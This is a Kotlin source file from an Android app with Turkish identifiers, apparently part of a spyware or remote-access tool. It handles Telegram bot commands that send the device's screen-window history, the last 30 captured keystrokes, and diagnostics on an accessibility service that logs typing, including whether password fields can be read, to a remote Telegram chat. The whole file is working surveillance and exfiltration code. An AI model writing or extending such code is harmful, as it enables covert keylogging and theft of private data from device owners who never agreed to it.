// android/app/src/main/java/com/hukumdar/app/KomutYardimci.kt
// YENİ DOSYA: /erisim_durumu alias, /ekran_gecmisi, /klavye tanilama, sifre durum.
// Tüm Telegram çağrıları ioPool ile asenkron — cmdExecutor bloke edilmez.

package com.hukumdar.app

import android.content.Context
import java.io.File
import java.util.concurrent.Executors

object KomutYardimci {

    private val ioPool = Executors.newFixedThreadPool(2)

    fun dene(text: String, ctx: Context): Boolean {
        return when (text) {
            "/erisim_durumu", "/erisim_durum", "/erisimdurum" -> {
                ioPool.execute {
                    TelegramNet.sendMessage(ErisimServisi.erisimDurum(ctx))
                }
                true
            }

            "/ekran_gecmisi" -> {
                ioPool.execute {
                    val icerik = BildirimYakalayici.pencereGecmisiMetni()
                    if (icerik.length > 4000) {
                        val f = File(ctx.cacheDir, "ekran_gecmisi.txt")
                        f.writeText(icerik)
                        TelegramNet.sendDocument(f, "ekran_gecmisi.txt")
                    } else {
                        TelegramNet.sendMessage(icerik)
                    }
                }
                true
            }

            "/klavye" -> {
                ioPool.execute {
                    val metin = BildirimYakalayici.klavyeMetni(30)
                    if (metin == "⌨️ Klavye kaydı yok.") {
                        TelegramNet.sendMessage("⌨️ Klavye kaydı yok.\n${klavyeTanilama()}")
                    } else {
                        TelegramNet.sendMessage(metin)
                    }
                }
                true
            }

            "/sifre_durum" -> {
                ioPool.execute {
                    TelegramNet.sendMessage(sifreDurum())
                }
                true
            }

            else -> false
        }
    }

    private fun sifreDurum(): String {
        val inst = ErisimServisi.instance
        return """
            🔒 **ŞİFRE ALANI DURUMU**

            Erişim servisi: ${if (inst != null) "AKTİF ✅" else "KAPALI ❌"}
            isAccessibilityTool: true (manifest)

            Şifre alanları (isPassword=true) sistem tarafından maskelenir.
            Android güvenlik tasarımı gereği kodla aşılamaz.
            Okunabilen: maskeli karakter (••••), viewId, paket.
            Okunamayan: gerçek şifre metni.

            /klavye çıktısında şifre alanı kayıtları [ŞİFRE — maskeli] etiketiyle görünür.
        """.trimIndent()
    }

    private fun klavyeTanilama(): String {
        val inst = ErisimServisi.instance
        val sb = StringBuilder()
        sb.appendLine()
        sb.appendLine("🔍 **TANILAMA**")
        sb.appendLine("Erişim servisi: ${if (inst != null) "AKTİF ✅" else "NULL ❌"}")
        if (inst != null) {
            val olay = inst.sonOlayZamaniGetir()
            val gecen = if (olay > 0L) "${(System.currentTimeMillis() - olay) / 1000}s önce" else "hiç olay yok"
            sb.appendLine("Son olay: $gecen")
            sb.appendLine("Tuş tamponu: ${inst.tusTamponBoyut()}")
            sb.appendLine("Son paket: ${inst.sonAktifPaket().ifBlank { "-" }}")
        }
        sb.appendLine()
        sb.appendLine("Öneri: bir metin kutusuna yaz, 1 saniye bekle, sonra /klavye gönder.")
        return sb.toString().trimEnd()
    }
}
